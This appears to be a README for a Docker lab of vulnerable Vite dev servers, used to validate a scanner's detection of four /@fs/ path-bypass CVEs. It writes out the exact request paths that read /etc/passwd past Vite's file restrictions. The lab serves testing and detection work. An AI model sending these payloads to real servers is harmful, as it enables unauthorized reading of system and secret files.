# Vite /@fs/ lab

Vite dev servers exposed to the network (`--host`), for the `/@fs/`
bypasses in `apps.vite-files`: files outside the project, which
`/@fs/etc/passwd` refuses (403), served anyway.

| Port | Vite | CVE-2025-30208 (`?raw??`) | CVE-2025-32395 (`#` in the path) | CVE-2025-31125 (`?import&?inline=1.wasm?init`) | CVE-2025-31486 (`?.svg?.wasm?init`) |
|---|---|---|---|---|---|
| 9161 | 6.2.2 | yes | yes | yes | yes |
| 9162 | 6.2.3 | | yes | yes | yes |
| 9165 | 6.2.4 | | yes | | yes |
| 9163 | 6.2.5 | | yes | | |
| 9164 | 6.2.6 | | | | |

`app/` is the `vite` lab's project. Each server installs its Vite at
start.

```sh
docker compose -f test/labs/vite-fs/compose.yaml up -d
python3 test/labs/vite-fs/validate.py
docker compose -f test/labs/vite-fs/compose.yaml down
```

Vite refuses HEAD for these paths, so the check reads `/etc/passwd`:
`/@fs/etc/passwd?raw??`, and `/@fs/<dir>/#/../…/etc/passwd`, where `<dir>`
is the first entry of the allow list Vite's 403 page names (the `#` sent
as written; Node passes it on). CVE-2025-31125 and CVE-2025-31486 serve the
file as a base64 data URL in a module, which the check decodes:
`/@fs/etc/passwd?import&?inline=1.wasm?init` and
`/etc/passwd?.svg?.wasm?init`.
